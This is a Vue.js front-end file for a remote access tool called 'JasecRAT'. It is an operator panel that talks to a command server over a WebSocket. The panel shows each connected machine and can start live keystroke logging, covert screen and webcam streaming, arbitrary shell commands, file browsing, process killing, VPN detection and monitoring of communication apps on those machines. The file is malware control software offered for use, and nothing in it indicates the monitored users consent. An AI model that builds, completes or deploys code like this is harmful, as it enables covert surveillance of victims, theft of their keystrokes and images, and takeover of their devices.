<template>
  <div id="app">
    <div class="container-fluid">
      <nav class="navbar navbar-dark bg-dark">
        <span class="navbar-brand">JasecRAT- Complete Monitoring</span>
        <div class="navbar-text">
          <span class="badge bg-success" v-if="websocket && websocket.readyState === WebSocket.OPEN">
            Connected
          </span>
          <span class="badge bg-danger" v-else>
            Disconnected
          </span>
          <span class="badge bg-info ms-2">Clients: {{ connectedClients.length }}</span>
        </div>
      </nav>
      
      <div class="row">
        <!-- Sidebar -->
        <div class="col-md-3 bg-light sidebar" style="max-height: 90vh; overflow-y: auto;">
          <div class="p-3">
            <div class="d-flex justify-content-between align-items-center mb-2">
              <h5>Connected Clients</h5>
              <button @click="fetchClients" class="btn btn-sm btn-outline-secondary" title="Refresh clients">
                🔄
              </button>
            </div>
            <div v-if="connectedClients.length === 0" class="text-center text-muted py-3">
              No clients connected
            </div>
            <div v-for="client in connectedClients" :key="client.id" 
                 class="client-item p-2 mb-2 border rounded"
                 :class="{ 'bg-primary text-white': selectedClient === client.id }"
                 @click="selectClient(client.id)">
              <strong>{{ client.hostname }}</strong>
              <br>
              <small :class="selectedClient === client.id ? 'text-light' : 'text-muted'">
                {{ client.platform }}
              </small>
              <span class="badge bg-success float-end">Online</span>
            </div>
          </div>

          <!-- Real-time System Stats -->
          <div class="p-3 border-top" v-if="selectedClient && systemStats">
            <h6>System Overview</h6>
            <div class="system-stats">
              <div class="mb-2">
                <small>CPU: {{ systemStats.cpu?.usage_percent || 0 }}%</small>
                <div class="progress" style="height: 5px;">
                  <div class="progress-bar" :style="`width: ${systemStats.cpu?.usage_percent || 0}%`"></div>
                </div>
              </div>
              <div class="mb-2">
                <small>RAM: {{ systemStats.memory?.percentage || 0 }}%</small>
                <div class="progress" style="height: 5px;">
                  <div class="progress-bar bg-warning" :style="`width: ${systemStats.memory?.percentage || 0}%`"></div>
                </div>
              </div>
              <div class="mb-2">
                <small>Disk: {{ systemStats.disks?.[0]?.percentage || 0 }}%</small>
                <div class="progress" style="height: 5px;">
                  <div class="progress-bar bg-info" :style="`width: ${systemStats.disks?.[0]?.percentage || 0}%`"></div>
                </div>
              </div>
            </div>
          </div>

          <!-- Quick Actions -->
          <div class="p-3 border-top" v-if="selectedClient">
            <h6>Quick Actions</h6>
            <div class="btn-group-vertical w-100">
              <button @click="sendCommand('system_info')" class="btn btn-sm btn-outline-primary mb-1">
                Refresh System Info
              </button>
              <button @click="sendCommand('process_list')" class="btn btn-sm btn-outline-secondary mb-1">
                View Processes
              </button>
              <button @click="sendCommand('network_info')" class="btn btn-sm btn-outline-info mb-1">
                Network Stats
              </button>
              <button @click="sendCommand('user_activity')" class="btn btn-sm btn-outline-warning mb-1">
                Activity Status
              </button>
            </div>
          </div>
        </div>
        
        <!-- Main Content -->
        <div class="col-md-9">
          <div v-if="selectedClient" class="p-3">
            <div class="d-flex justify-content-between align-items-center mb-3">
              <h4>Remote Management: {{ getClientHostname(selectedClient) }}</h4>
              <div>
                <button @click="sendSystemCommand('lock_device')" class="btn btn-sm btn-warning me-1">Lock Device</button>
                <button @click="sendSystemCommand('system_reboot')" class="btn btn-sm btn-danger me-1">Reboot</button>
                <button @click="sendSystemCommand('system_shutdown')" class="btn btn-sm btn-dark">Shutdown</button>
              </div>
            </div>
            
            <!-- Tab Navigation -->
            <ul class="nav nav-tabs">
              <li class="nav-item" v-for="tab in tabs" :key="tab.id">
                <a class="nav-link" :class="{ active: currentTab === tab.id }" 
                   @click="currentTab = tab.id" style="cursor: pointer;">
                  {{ tab.name }}
                </a>
              </li>
            </ul>
            
            <!-- Tab Content -->
            <div class="tab-content p-3 border" style="min-height: 500px;">
              
              <!-- System Monitoring Tab -->
              <div v-if="currentTab === 'system'" class="system-tab">
                <div class="row">
                  <div class="col-md-6">
                    <h5>Hardware Information</h5>
                    <div class="card mb-3">
                      <div class="card-header">
                        <button @click="sendCommand('system_info')" class="btn btn-sm btn-primary float-end">
                          Refresh
                        </button>
                        CPU & Memory
                      </div>
                      <div class="card-body">
                        <div v-if="systemStats">
                          <p><strong>CPU Usage:</strong> {{ systemStats.cpu?.usage_percent }}%</p>
                          <p><strong>Memory Usage:</strong> {{ systemStats.memory?.percentage }}%</p>
                          <p><strong>Total Memory:</strong> {{ formatBytes(systemStats.memory?.total) }}</p>
                          <p><strong>Platform:</strong> {{ systemStats.platform?.system }} {{ systemStats.platform?.version }}</p>
                        </div>
                        <div v-else>
                          <p>No system data available</p>
                          <button @click="sendCommand('system_info')" class="btn btn-sm btn-primary">
                            Load System Info
                          </button>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">Installed Software</div>
                      <div class="card-body">
                        <button @click="sendCommand('installed_software')" class="btn btn-sm btn-primary mb-2">
                          Load Software List
                        </button>
                        <div v-if="installedSoftware.length > 0" style="max-height: 300px; overflow-y: auto;">
                          <div v-for="software in installedSoftware.slice(0, 20)" :key="software.name" class="border-bottom py-1">
                            <strong>{{ software.name }}</strong>
                            <br>
                            <small class="text-muted">Version: {{ software.version }}</small>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-6">
                    <h5>Real-time Monitoring</h5>
                    <div class="card mb-3">
                      <div class="card-header">Process Manager</div>
                      <div class="card-body">
                        <button @click="sendCommand('process_list')" class="btn btn-sm btn-primary mb-2">
                          Refresh Processes
                        </button>
                        <div v-if="processList.length > 0" style="max-height: 200px; overflow-y: auto;">
                          <div v-for="process in processList.slice(0, 10)" :key="process.pid" 
                               class="d-flex justify-content-between border-bottom py-1">
                            <span>{{ process.name }}</span>
                            <span class="text-muted">PID: {{ process.pid }}</span>
                            <button @click="killProcess(process.pid)" class="btn btn-sm btn-danger btn-sm">
                              Kill
                            </button>
                          </div>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">Peripheral Devices</div>
                      <div class="card-body">
                        <button @click="sendCommand('peripheral_devices')" class="btn btn-sm btn-primary mb-2">
                          Scan Devices
                        </button>
                        <div v-if="peripheralDevices.length > 0">
                          <div v-for="device in peripheralDevices" :key="device.name" class="border-bottom py-1">
                            <strong>{{ device.type }}:</strong> {{ device.name }}
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              <!-- User Activity Tab -->
              <div v-if="currentTab === 'activity'" class="activity-tab">
                <div class="row">
                  <div class="col-md-6">
                    <h5>Real-time Activity</h5>
                    <div class="card mb-3">
                      <div class="card-header">
                        Current Activity
                        <button @click="sendCommand('user_activity')" class="btn btn-sm btn-primary float-end">
                          Refresh
                        </button>
                      </div>
                      <div class="card-body">
                        <div v-if="userActivity">
                          <p><strong>Active Window:</strong> {{ userActivity.active_window }}</p>
                          <p><strong>Idle Time:</strong> {{ Math.round(userActivity.idle_time_seconds / 60) }} minutes</p>
                          <p><strong>Status:</strong> 
                            <span :class="userActivity.is_active ? 'text-success' : 'text-warning'">
                              {{ userActivity.is_active ? 'Active' : 'Idle' }}
                            </span>
                          </p>
                          <p><strong>Keystrokes:</strong> {{ userActivity.keystrokes_count }}</p>
                          <p><strong>Mouse Clicks:</strong> {{ userActivity.mouse_clicks_count }}</p>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">Live Keystroke Monitor</div>
                      <div class="card-body">
                        <div class="keystroke-monitor border p-2 bg-dark text-light" style="height: 200px; overflow-y: auto; font-family: monospace;">
                          <div v-for="keystroke in keystrokes.slice(-30)" :key="keystroke.timestamp" class="mb-1">
                            <small>[{{ formatTime(keystroke.timestamp) }}]</small> 
                            <span :class="keystroke.action === 'press' ? 'text-success' : 'text-warning'">
                              {{ keystroke.key }}
                            </span>
                            <br>
                            <small class="text-muted">{{ keystroke.active_window }}</small>
                          </div>
                        </div>
                        <button @click="sendCommand('keystroke_log')" class="btn btn-sm btn-primary mt-2">
                          Load Full History
                        </button>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-6">
                    <h5>Window History</h5>
                    <div class="card">
                      <div class="card-header">
                        Window Activity
                        <button @click="sendCommand('window_history')" class="btn btn-sm btn-primary float-end">
                          Refresh
                        </button>
                      </div>
                      <div class="card-body">
                        <div v-if="windowHistory.length > 0" style="max-height: 400px; overflow-y: auto;">
                          <div v-for="window in windowHistory.slice(-30)" :key="window.timestamp" class="border-bottom py-1">
                            <strong>{{ window.window_title }}</strong>
                            <br>
                            <small class="text-muted">{{ formatTime(window.timestamp) }}</small>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              <!-- Network Monitoring Tab -->
              <div v-if="currentTab === 'network'" class="network-tab">
                <div class="row">
                  <div class="col-md-6">
                    <h5>Network Information</h5>
                    <div class="card mb-3">
                      <div class="card-header">
                        <button @click="sendCommand('network_info')" class="btn btn-sm btn-primary float-end">
                          Refresh
                        </button>
                        Network Stats
                      </div>
                      <div class="card-body">
                        <div v-if="networkInfo">
                          <p><strong>Public IP:</strong> {{ networkInfo.public_ip }}</p>
                          <p><strong>VPN Detected:</strong> 
                            <span :class="networkInfo.vpn_detected ? 'text-danger' : 'text-success'">
                              {{ networkInfo.vpn_detected ? 'Yes' : 'No' }}
                            </span>
                          </p>
                          <p><strong>Upload:</strong> {{ formatBytes(networkInfo.bandwidth?.bytes_sent) }}</p>
                          <p><strong>Download:</strong> {{ formatBytes(networkInfo.bandwidth?.bytes_recv) }}</p>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">Communication Apps</div>
                      <div class="card-body">
                        <div v-if="communicationApps.active_communication_apps">
                          <p><strong>Active Apps:</strong></p>
                          <div v-for="app in communicationApps.active_communication_apps" :key="app" class="badge bg-primary me-1">
                            {{ app }}
                          </div>
                          <p v-if="communicationApps.active_communication_apps.length === 0" class="text-muted">
                            No communication apps detected
                          </p>
                        </div>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-6">
                    <h5>Network Connections</h5>
                    <div class="card">
                      <div class="card-body">
                        <div v-if="networkInfo && networkInfo.connections" style="max-height: 400px; overflow-y: auto;">
                          <div v-for="conn in networkInfo.connections.slice(0, 20)" :key="conn.fd" class="border-bottom py-1">
                            <small>
                              <strong>{{ conn.status }}</strong> - 
                              {{ conn.laddr }} 
                              <span v-if="conn.raddr">→ {{ conn.raddr }}</span>
                              <br>
                              <span class="text-muted">PID: {{ conn.pid }}</span>
                            </small>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              <!-- File Monitoring Tab -->
              <div v-if="currentTab === 'files'" class="file-monitoring-tab">
                <div class="row">
                  <div class="col-md-8">
                    <h5>File Explorer</h5>
                    <div class="card mb-3">
                      <div class="card-header">
                        <div class="d-flex justify-content-between align-items-center">
                          <div>
                            <button @click="navigateToRoot()" class="btn btn-sm btn-outline-primary me-2">
                              🖴 Drives
                            </button>
                            <button @click="refreshFileList()" class="btn btn-sm btn-outline-secondary">
                              🔄 Refresh
                            </button>
                          </div>
                          <small class="text-muted">{{ currentDirectory }}</small>
                        </div>
                      </div>
                      <div class="card-body">
                        <!-- Breadcrumb Navigation -->
                        <nav aria-label="breadcrumb">
                          <ol class="breadcrumb">
                            <li class="breadcrumb-item">
                              <a href="#" @click="navigateToRoot()" class="text-decoration-none">Root</a>
                            </li>
                            <li v-for="(part, index) in pathParts" :key="index" 
                                class="breadcrumb-item" :class="{ 'active': index === pathParts.length - 1 }">
                              <a v-if="index < pathParts.length - 1" href="#" 
                                 @click="navigateToPath(getPartialPath(index))" 
                                 class="text-decoration-none">
                                {{ part }}
                              </a>
                              <span v-else>{{ part }}</span>
                            </li>
                          </ol>
                        </nav>

                        <!-- File List -->
                        <div style="max-height: 400px; overflow-y: auto;">
                          <table class="table table-sm table-hover">
                            <thead>
                              <tr>
                                <th>Name</th>
                                <th>Size</th>
                                <th>Modified</th>
                                <th>Type</th>
                              </tr>
                            </thead>
                            <tbody>
                              <!-- Parent Directory -->
                              <tr v-if="!isRootDirectory" @click="navigateToParent()" style="cursor: pointer;">
                                <td colspan="4" class="text-primary">
                                  📁 ..
                                </td>
                              </tr>
                              
                              <!-- Directories -->
                              <tr v-for="file in directories" :key="file.path" 
                                  @click="navigateToDirectory(file.path)" 
                                  style="cursor: pointer;" class="directory-row">
                                <td>
                                  <span v-if="file.type === 'drive'">🖴</span>
                                  <span v-else>📁</span>
                                  {{ file.name }}
                                </td>
                                <td>{{ file.type === 'drive' ? formatBytes(file.size) : '-' }}</td>
                                <td>{{ file.modified ? new Date(file.modified * 1000).toLocaleString() : '-' }}</td>
                                <td>
                                  <span v-if="file.type === 'drive'" class="badge bg-success">Drive</span>
                                  <span v-else class="badge bg-info">Directory</span>
                                </td>
                              </tr>
                              
                              <!-- Files -->
                              <tr v-for="file in files" :key="file.path" class="file-row">
                                <td>📄 {{ file.name }}</td>
                                <td>{{ formatFileSize(file.size) }}</td>
                                <td>{{ new Date(file.modified * 1000).toLocaleString() }}</td>
                                <td><span class="badge bg-secondary">File</span></td>
                              </tr>
                            </tbody>
                          </table>
                          
                          <div v-if="fileList.length === 0 && !isRootDirectory" class="text-center text-muted p-3">
                            No files or directories found
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-4">
                    <h5>Quick Actions</h5>
                    
                    <!-- Drive List -->
                    <div class="card mb-3">
                      <div class="card-header">Available Drives</div>
                      <div class="card-body">
                        <button @click="loadDrives()" class="btn btn-sm btn-primary mb-2">
                          Load Drives
                        </button>
                        <div v-if="drives.length > 0">
                          <div v-for="drive in drives" :key="drive.drive" 
                               class="d-flex justify-content-between align-items-center border-bottom py-1">
                            <span>🖴 Drive {{ drive.drive }}:</span>
                            <button @click="navigateToPath(drive.path)" class="btn btn-sm btn-outline-primary">
                              Open
                            </button>
                          </div>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">File System Events</div>
                      <div class="card-body">
                        <button @click="sendCommand('file_events')" class="btn btn-sm btn-primary mb-2">
                          Refresh Events
                        </button>
                        <div v-if="fileEvents.length > 0" style="max-height: 300px; overflow-y: auto;">
                          <div v-for="event in fileEvents.slice(-10)" :key="event.timestamp" class="border-bottom py-1">
                            <small>
                              <span :class="getEventColor(event.event_type)" class="badge me-1">
                                {{ event.event_type }}
                              </span>
                              {{ event.file_path }}
                              <br>
                              <span class="text-muted">{{ formatTime(event.timestamp) }}</span>
                            </small>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              <!-- Remote Control Tab -->
              <div v-if="currentTab === 'remote'" class="remote-control-tab">
                <div class="row">
                  <div class="col-md-6">
                    <h5>System Control</h5>
                    <div class="card mb-3">
                      <div class="card-body">
                        <div class="btn-group-vertical w-100">
                          <button @click="sendSystemCommand('lock_device')" class="btn btn-warning mb-2">
                            🔒 Lock Device
                          </button>
                          <button @click="sendSystemCommand('system_reboot')" class="btn btn-danger mb-2">
                            🔄 Reboot System
                          </button>
                          <button @click="sendSystemCommand('system_shutdown')" class="btn btn-dark mb-2">
                            ⏻ Shutdown System
                          </button>
                        </div>
                      </div>
                    </div>

                    <div class="card">
                      <div class="card-header">Process Management</div>
                      <div class="card-body">
                        <button @click="sendCommand('process_list')" class="btn btn-sm btn-primary mb-2">
                          Refresh Process List
                        </button>
                        <div v-if="processList.length > 0" style="max-height: 300px; overflow-y: auto;">
                          <div v-for="process in processList.slice(0, 15)" :key="process.pid" 
                               class="d-flex justify-content-between align-items-center border-bottom py-1">
                            <div>
                              <strong>{{ process.name }}</strong>
                              <br>
                              <small class="text-muted">PID: {{ process.pid }} | CPU: {{ process.cpu_percent }}%</small>
                            </div>
                            <button @click="killProcess(process.pid)" class="btn btn-sm btn-danger">
                              Kill
                            </button>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-6">
                    <h5>Shell Commands</h5>
                    <div class="card">
                      <div class="card-body">
                        <div class="command-history border p-2 mb-2" style="height: 300px; overflow-y: auto;">
                          <div v-for="cmd in commandHistory" :key="cmd.id" class="mb-2">
                            <strong>$ {{ cmd.command }}</strong>
                            <pre class="bg-dark text-light p-2">{{ cmd.result }}</pre>
                          </div>
                        </div>
                        <div class="input-group">
                          <input v-model="shellCommand" @keyup.enter="executeShell" 
                                 type="text" class="form-control" placeholder="Enter command...">
                          <button @click="executeShell" class="btn btn-primary">Execute</button>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              <!-- Media Capture Tab -->
              <div v-if="currentTab === 'media'" class="media-capture-tab">
                <div class="row">
                  <div class="col-md-6">
                    <h5>Screen Capture</h5>
                    <div class="card mb-3">
                      <div class="card-body text-center">
                        <div class="btn-group mb-3">
                          <button @click="startScreenStreaming()" class="btn btn-success">
                            ▶ Start Live Screen
                          </button>
                          <button @click="stopScreenStreaming()" class="btn btn-danger">
                            ⏹ Stop Live Screen
                          </button>
                        </div>
                        <button @click="sendCommand('screen_capture')" class="btn btn-primary mb-3">
                          📸 Single Capture
                        </button>
                        <div v-if="screenshot">
                          <img :src="'data:image/jpeg;base64,' + screenshot" class="img-fluid rounded border" alt="Screen Capture">
                          <p class="mt-2 text-muted">Last updated: {{ new Date().toLocaleTimeString() }}</p>
                        </div>
                        <div v-else class="text-muted p-3">
                          No screen capture available. Start live streaming or take a single capture.
                        </div>
                      </div>
                    </div>
                  </div>

                  <div class="col-md-6">
                    <h5>Webcam Capture</h5>
                    <div class="card">
                      <div class="card-body text-center">
                        <div class="btn-group mb-3">
                          <button @click="startWebcamStreaming()" class="btn btn-success">
                            ▶ Start Live Webcam
                          </button>
                          <button @click="stopWebcamStreaming()" class="btn btn-danger">
                            ⏹ Stop Live Webcam
                          </button>
                        </div>
                        <button @click="sendCommand('webcam_capture')" class="btn btn-primary mb-3">
                          📷 Single Capture
                        </button>
                        <div v-if="webcamImage">
                          <img :src="'data:image/jpeg;base64,' + webcamImage" class="img-fluid rounded border" alt="Webcam Capture">
                          <p class="mt-2 text-muted">Last updated: {{ new Date().toLocaleTimeString() }}</p>
                        </div>
                        <div v-else-if="webcamError" class="alert alert-warning">
                          {{ webcamError }}
                        </div>
                        <div v-else class="text-muted p-3">
                          No webcam capture available. Start live streaming or take a single capture.
                        </div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

            </div>
          </div>
          
          <div v-else class="p-3 text-center">
            <h5>Select a client to begin remote management</h5>
            <p class="text-muted">Connected clients will appear in the sidebar</p>
            <button @click="fetchClients" class="btn btn-primary mt-2">
              Refresh Client List
            </button>
          </div>
        </div>
      </div>
    </div>
  </div>
</template>

<script>
export default {
  name: 'App',
  data() {
    return {
      websocket: null,
      connectedClients: [],
      selectedClient: null,
      
      // Tabs configuration
      tabs: [
        { id: 'system', name: 'System Monitoring' },
        { id: 'activity', name: 'User Activity' },
        { id: 'network', name: 'Network' },
        { id: 'files', name: 'File Monitoring' },
        { id: 'remote', name: 'Remote Control' },
        { id: 'media', name: 'Media Capture' }
      ],
      currentTab: 'system',
      
      // Data storage
      systemStats: null,
      installedSoftware: [],
      peripheralDevices: [],
      processList: [],
      userActivity: null,
      keystrokes: [],
      mouseClicks: [],
      windowHistory: [],
      networkInfo: null,
      communicationApps: {},
      fileEvents: [],
      fileList: [],
      
      // Command history
      shellCommand: '',
      commandHistory: [],
      
      // File Explorer data
      currentDirectory: 'C:\\',
      isRootDirectory: false,
      pathParts: [],
      drives: [],
      directories: [],
      files: [],
      
      // Media
      screenshot: null,
      webcamImage: null,
      webcamError: null,

      // Monitoring intervals
      screenMonitoringInterval: null,
      webcamMonitoringInterval: null,

      // Real-time flags
      isScreenStreaming: false,
      isWebcamStreaming: false
    }
  },
  mounted() {
    this.connectWebSocket();
    this.fetchClients(); // Load clients from REST API on startup
    this.WebSocket = WebSocket; // Make WebSocket available in template
  },
  beforeUnmount() {
    // Clean up intervals when component is destroyed
    this.stopScreenStreaming();
    this.stopWebcamStreaming();
  },
  methods: {
    
    connectWebSocket() {
      const adminId = 'admin_' + Math.random().toString(36).substr(2, 9);
      const orgId = 'test_org';
      
      this.websocket = new WebSocket(`ws://localhost:8080/ws/admin/${adminId}/${orgId}`);
      
      this.websocket.onmessage = (event) => {
        const data = JSON.parse(event.data);
        this.handleMessage(data);
      };
      
      this.websocket.onopen = () => {
        console.log('Connected to JasecRAT server');
        // Clients will be sent automatically via the updated backend
      };
      
      this.websocket.onerror = (error) => {
        console.error('WebSocket error:', error);
      };

      this.websocket.onclose = () => {
        console.log('WebSocket connection closed');
        // Attempt to reconnect after 3 seconds
        setTimeout(() => {
          this.connectWebSocket();
        }, 3000);
      };
    },
    
    async fetchClients() {
      try {
        const response = await fetch('http://localhost:8080/api/organizations/test_org/clients');
        if (response.ok) {
          const clients = await response.json();
          this.connectedClients = clients;
          console.log('Fetched clients:', clients);
        } else {
          console.error('Failed to fetch clients:', response.status);
        }
      } catch (error) {
        console.error('Failed to fetch clients:', error);
      }
    },
    
    handleMessage(data) {
      if (data.type === 'client_connected') {
        this.addOrUpdateClient(data);
      } else if (data.type === 'client_disconnected') {
        this.removeClient(data.client_id);
      } else if (data.type === 'client_message') {
        this.handleClientMessage(data.client_id, data.data);
      } else if (data.type.startsWith('realtime_')) {
        this.handleRealtimeData(data);
      }
    },

    handleRealtimeData(data) {
      switch (data.type) {
        case 'realtime_keystroke_update':
          this.keystrokes = [...this.keystrokes, ...data.data].slice(-100);
          break;
        case 'realtime_screen_frame':
          this.screenshot = data.data.image;
          break;
        case 'realtime_webcam_frame':
          this.webcamImage = data.data.image;
          this.webcamError = null;
          break;
      }
    },

    addOrUpdateClient(clientData) {
      const existingIndex = this.connectedClients.findIndex(c => c.id === clientData.client_id);
      if (existingIndex >= 0) {
        // Update existing client
        this.connectedClients[existingIndex] = { 
          ...this.connectedClients[existingIndex], 
          ...clientData,
          is_online: true 
        };
      } else {
        // Add new client
        this.connectedClients.push({
          id: clientData.client_id,
          client_id: clientData.client_id,
          hostname: clientData.hostname,
          platform: clientData.platform,
          is_online: true
        });
      }
    },

    removeClient(clientId) {
      this.connectedClients = this.connectedClients.filter(c => c.id !== clientId);
      if (this.selectedClient === clientId) {
        this.selectedClient = null;
        this.stopScreenStreaming();
        this.stopWebcamStreaming();
      }
    },
    
    handleClientMessage(clientId, data) {
      // Handle different types of incoming data
      switch (data.type) {
        case 'system_info':
        case 'comprehensive_system_info':
          this.updateClientInfo(clientId, data);
          break;
          
        case 'system_performance_update':
          this.systemStats = data.data;
          break;
          
        case 'installed_software':
          this.installedSoftware = data.data || [];
          break;
          
        case 'peripheral_devices':
          this.peripheralDevices = data.data || [];
          break;
          
        case 'user_activity_update':
          this.userActivity = data.data;
          break;
          
        case 'network_update':
          this.networkInfo = data.data;
          break;
          
        case 'communication_apps_update':
          this.communicationApps = data.data;
          break;
          
        case 'file_events_update':
          this.fileEvents = data.data || [];
          break;
          
        case 'command_result':
          this.handleCommandResult(data);
          break;
          
        default:
          // Handle other data types
          if (data.data) {
            console.log('Received data:', data.type, data.data);
          }
      }
    },
    
    updateClientInfo(clientId, info) {
      const existing = this.connectedClients.find(c => c.id === clientId);
      if (!existing) {
        this.connectedClients.push({
          id: clientId,
          hostname: info.hostname || info.data?.platform?.hostname,
          platform: info.platform || info.data?.platform?.system,
          ...info
        });
      }
      
      // Store system stats if available
      if (info.data) {
        this.systemStats = info.data;
      }
    },
    
    // File Explorer Methods
    navigateToRoot() {
      this.currentDirectory = 'root';
      this.sendCommand('file_list', { path: 'root' });
    },
    
    navigateToDirectory(path) {
      this.currentDirectory = path;
      this.sendCommand('file_list', { path: path });
    },
    
    navigateToParent() {
      const parentPath = this.getParentPath(this.currentDirectory);
      this.navigateToDirectory(parentPath);
    },
    
    navigateToPath(path) {
      this.currentDirectory = path;
      this.sendCommand('file_list', { path: path });
    },
    
    refreshFileList() {
      this.sendCommand('file_list', { path: this.currentDirectory });
    },
    
    loadDrives() {
      this.sendCommand('get_drives');
    },
    
    getParentPath(path) {
      if (path === 'root' || path === '/' || path === '\\') return path;
      const pathObj = path.split(/[\\/]/);
      pathObj.pop();
      if (pathObj.length === 0) return 'root';
      return pathObj.join('\\') + '\\';
    },
    
    getPartialPath(index) {
      if (this.currentDirectory === 'root') return 'root';
      const parts = this.pathParts.slice(0, index + 1);
      if (this.currentDirectory.includes('\\')) {
        return parts.join('\\') + '\\';
      } else {
        return '/' + parts.join('/');
      }
    },
    
    startScreenStreaming() {
      this.isScreenStreaming = true;
      this.sendCommand('start_screen_stream');
    },
    
    stopScreenStreaming() {
      this.isScreenStreaming = false;
      this.sendCommand('stop_screen_stream');
    },
    
    startWebcamStreaming() {
      this.isWebcamStreaming = true;
      this.sendCommand('start_webcam_stream');
    },
    
    stopWebcamStreaming() {
      this.isWebcamStreaming = false;
      this.sendCommand('stop_webcam_stream');
    },
    
    selectClient(clientId) {
      this.selectedClient = clientId;
      // Load initial data when client is selected
      this.sendCommand('system_info');
      this.sendCommand('user_activity');
      // Initialize file explorer
      this.navigateToRoot();
    },
    
    sendCommand(commandType, additionalData = {}) {
      if (!this.selectedClient || !this.websocket) return;
      
      const command = {
        type: commandType,
        command_id: Date.now().toString(),
        ...additionalData
      };
      
      this.websocket.send(JSON.stringify({
        client_id: this.selectedClient,
        ...command
      }));
      
      console.log('Sent command:', commandType);
    },

    sendSystemCommand(commandType) {
      if (!this.selectedClient || !this.websocket) return;
      
      if (confirm(`Are you sure you want to ${commandType.replace('_', ' ')}?`)) {
        const command = {
          type: commandType,
          command_id: Date.now().toString()
        };
        
        this.websocket.send(JSON.stringify({
          client_id: this.selectedClient,
          ...command
        }));
        
        console.log('Sent system command:', commandType);
      }
    },
    
    executeShell() {
      if (!this.shellCommand.trim()) return;
      
      this.sendCommand('shell', { command: this.shellCommand });
      
      this.commandHistory.push({
        id: Date.now().toString(),
        command: this.shellCommand,
        result: 'Executing...'
      });
      
      this.shellCommand = '';
    },
    
    killProcess(pid) {
      if (confirm(`Are you sure you want to kill process ${pid}?`)) {
        this.sendCommand('kill_process', { pid: pid });
      }
    },
    
    handleCommandResult(result) {
      if (result.type === 'command_result') {
        const commandId = result.command_id;
        
        // Update command history
        const cmdIndex = this.commandHistory.findIndex(cmd => cmd.id === commandId);
        if (cmdIndex !== -1) {
          this.commandHistory[cmdIndex].result = JSON.stringify(result.result, null, 2);
        }
        
        // Handle specific command results
        if (result.result.files) {
          this.fileList = result.result.files;
          this.currentDirectory = result.result.path || this.currentDirectory;
          this.isRootDirectory = result.result.is_root || false;
          
          // Update path parts for breadcrumb
          if (this.currentDirectory === 'root') {
            this.pathParts = [];
          } else {
            this.pathParts = this.currentDirectory.split(/[\\/]/).filter(part => part);
          }
          
          // Separate directories and files
          this.directories = this.fileList.filter(file => file.is_directory);
          this.files = this.fileList.filter(file => !file.is_directory);
          
        } else if (result.result.drives) {
          this.drives = result.result.drives;
        } else if (result.result.screenshot) {
          this.screenshot = result.result.screenshot;
        } else if (result.result.webcam_image) {
          this.webcamImage = result.result.webcam_image;
        } else if (result.result.error && result.result.error.includes('Webcam')) {
          this.webcamError = result.result.error;
        } else if (result.result.processes) {
          this.processList = result.result.processes;
        } else if (result.result.keystrokes) {
          this.keystrokes = result.result.keystrokes;
        } else if (result.result.window_history) {
          this.windowHistory = result.result.window_history;
        } else if (result.result.file_events) {
          this.fileEvents = result.result.file_events;
        } else if (result.result.current_directory) {
          this.currentDirectory = result.result.current_directory;
        }
        
        // Store other results directly
        if (result.result && !this.fileList && !this.screenshot && !this.webcamImage) {
          console.log('Command result:', result.result);
        }
      }
    },
    
    getClientHostname(clientId) {
      const client = this.connectedClients.find(c => c.id === clientId);
      return client ? client.hostname : 'Unknown';
    },
    
    formatFileSize(bytes) {
      if (bytes === 0) return '0 Bytes';
      const k = 1024;
      const sizes = ['Bytes', 'KB', 'MB', 'GB'];
      const i = Math.floor(Math.log(bytes) / Math.log(k));
      return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
    },
    
    formatBytes(bytes) {
      if (bytes === 0) return '0 Bytes';
      const k = 1024;
      const sizes = ['Bytes', 'KB', 'MB', 'GB', 'TB'];
      const i = Math.floor(Math.log(bytes) / Math.log(k));
      return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
    },
    
    formatTime(timestamp) {
      return new Date(timestamp).toLocaleTimeString();
    },
    
    getEventColor(eventType) {
      const colors = {
        'created': 'bg-success',
        'modified': 'bg-warning',
        'deleted': 'bg-danger',
        'moved': 'bg-info'
      };
      return colors[eventType] || 'bg-secondary';
    }
  }
}
</script>

<style scoped>
.client-item {
  cursor: pointer;
  transition: all 0.2s;
}

.client-item:hover {
  background-color: #e9ecef;
  transform: translateX(2px);
}

.sidebar {
  min-height: calc(100vh - 76px);
  border-right: 1px solid #dee2e6;
}

.nav-link {
  cursor: pointer;
}

.system-stats {
  font-size: 0.85rem;
}

.progress {
  background-color: #e9ecef;
}

.card {
  box-shadow: 0 0.125rem 0.25rem rgba(0, 0, 0, 0.075);
  margin-bottom: 1rem;
}

.card-header {
  background-color: #f8f9fa;
  font-weight: 600;
}

.btn-group-vertical .btn {
  text-align: left;
}

.badge {
  font-size: 0.7em;
}

pre {
  white-space: pre-wrap;
  word-wrap: break-word;
  font-size: 0.8rem;
  margin: 0;
}

.keystroke-monitor {
  font-family: 'Courier New', monospace;
  font-size: 0.9rem;
}

.directory-row:hover, .file-row:hover {
  background-color: #f8f9fa;
}

.breadcrumb {
  margin-bottom: 1rem;
  background-color: #e9ecef;
  padding: 0.75rem 1rem;
  border-radius: 0.25rem;
}

.breadcrumb-item + .breadcrumb-item::before {
  content: ">";
}
</style>